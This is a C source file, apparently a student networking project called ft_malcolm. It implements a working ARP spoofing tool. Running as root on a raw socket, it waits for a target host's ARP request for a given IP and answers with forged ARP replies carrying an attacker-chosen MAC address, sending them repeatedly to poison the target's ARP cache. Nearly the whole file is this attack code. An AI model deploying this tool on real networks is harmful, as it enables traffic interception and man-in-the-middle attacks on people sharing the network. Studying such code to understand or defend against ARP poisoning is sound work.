#include "ft_malcolm.h"

bool find_interface(char *ifname_out, size_t ifname_size)
{
    struct ifaddrs *ifaddr, *ifa;

    if (getifaddrs(&ifaddr) == -1) {
        PRINT_ERROR("getifaddrs failed\n");
        return false;
    }

    bool found = false;
    for (ifa = ifaddr; ifa != NULL; ifa = ifa->ifa_next) {
        if (ifa->ifa_addr == NULL)
            continue;
        if (ifa->ifa_addr->sa_family != AF_PACKET)
            continue;
        if (!(ifa->ifa_flags & IFF_UP))
            continue;
        if (ifa->ifa_flags & IFF_LOOPBACK)
            continue;

        ft_strlcpy(ifname_out, "enp0s8", ifname_size - 1); // change this later
        // ft_strlcpy(ifname_out, ifa->ifa_name, ifname_size - 1); // change this later
        ifname_out[ifname_size - 1] = '\0';
        found = true;
        break;
    }

    freeifaddrs(ifaddr);
    return found;
}




bool resolve_hostname(const char *str, uint8_t ip[4]) {
    struct addrinfo hints, *res;
    ft_memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_INET; // force IPv4
    hints.ai_socktype = SOCK_DGRAM;

    int status = getaddrinfo(str, NULL, &hints, &res);
    if (status != 0) {
        PRINT_ERROR("Invalid ip\n");
        return false;
    }

    struct sockaddr_in *addr = (struct sockaddr_in *)res->ai_addr;
    ft_memcpy(ip, &addr->sin_addr.s_addr, 4);

    freeaddrinfo(res);
    return true;
}

int main(int ac, char **av) {
    print_banner();
    int uid = getuid();
    if (uid != 0) {
        PRINT_ERROR("You must be root");
        exit(1);
    }
    if (ac != 5) {
        fprintf(stderr, RED BOLD"[!] Usage:\n"
                    "\t %s <source ip> <source mac address> <target ip> <target mac address>\n\n"
                    "<source ip>: The ip address wish the target will look for it's associated mac address\n"
                    "<source mac>: The spoofed mac address wish we will send as a reply to the target\n"
                    "<target ip>: The ip address of who will send the inital arp request\n"
                    "<target mac address>: The mac address of who will send the initial request\n"
                    RESET, av[0]);
        return 1;
    }

    arp_params params;
    if (!parse_ip(av[1], params.source_ip) || !parse_mac(av[2], params.source_mac) || !parse_ip(av[3], params.target_ip) || !parse_mac(av[4], params.target_mac)) {
        return 1;
    }
    print_arp_params(&params);

    char ifname[IF_NAMESIZE];
    if (!find_interface(ifname, sizeof(ifname))) {
        PRINT_ERROR("No available interface found");
        exit(1);
    }
    printf("Found available interface: %s\n", ifname);

    unsigned int ifindex = if_nametoindex(ifname);
    if (ifindex == 0) {
        PRINT_ERROR("if_nametoindex failed");
        exit(1);
    }

    int sock = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ARP));
    if (sock < 0) {
        PRINT_ERROR("SOCKET failed");
        exit(1);
    }

    uint8_t buff[2048];
    while (1) {
        ssize_t n = recvfrom(sock, buff, sizeof(buff), 0, NULL, NULL);
        if (n < (ssize_t)sizeof(eth_arp_frame))
            continue;
        
        eth_arp_frame *frame = (eth_arp_frame *)buff;

        if (ntohs(frame->eth.ether_type) != ETHERTYPE_ARP) {
            continue;
        }

        // if it's not a request pass
        if (ntohs(frame->arp.op_code) != 1) {
            continue;
        }

        // filter the packet by the target ip
        if (ft_memcmp(frame->arp.source_protocol_addr, params.target_ip, sizeof(params.target_ip)) != 0 ||
             ft_memcmp(frame->arp.target_protocol_addr, params.source_ip, sizeof(params.source_ip)) != 0) {
            continue;
        }

        printf("Incomming packet: \n");
        print_packet_info(&frame->arp, true);

        struct sockaddr_ll addr = {0};
        addr.sll_family = AF_PACKET;
        addr.sll_protocol = htons(ETH_P_ARP);
        addr.sll_ifindex = if_nametoindex(ifname);
        addr.sll_halen = 6;
        ft_memcpy(addr.sll_addr, params.target_mac, 6);
        

        eth_arp_frame reply = {0};
        reply.eth.ether_type = htons(ETHERTYPE_ARP);
        ft_memcpy(reply.eth.ether_shost, params.source_mac, 6);
        ft_memcpy(reply.eth.ether_dhost, params.target_mac, 6);

        reply.arp.hardware_type = htons(1);
        reply.arp.protocol_type = htons(0x800);
        reply.arp.hardware_size = 6;
        reply.arp.protocol_address_length = 4;
        reply.arp.op_code = htons(2);
        ft_memcpy(reply.arp.source_hardware_addr, params.source_mac, 6);
        ft_memcpy(reply.arp.source_protocol_addr, params.source_ip, 4);
        ft_memcpy(reply.arp.target_hardware_addr, params.target_mac, 6);
        ft_memcpy(reply.arp.target_protocol_addr, params.target_ip, 4);

        for  (int x = 0; x < 50;  x++) {
            printf("sending reply\n");
            int sent = sendto(sock, &reply, sizeof(reply), 0, (struct sockaddr *)&addr, sizeof(addr));
            if (sent < 0) {
                PRINT_ERROR("sendto failed");
                exit(1);
            }
            print_packet_info(&reply.arp, false);
            printf("sending reply %d\n", x);
            sleep(1);
        }
        break;
    }
    close(sock);

}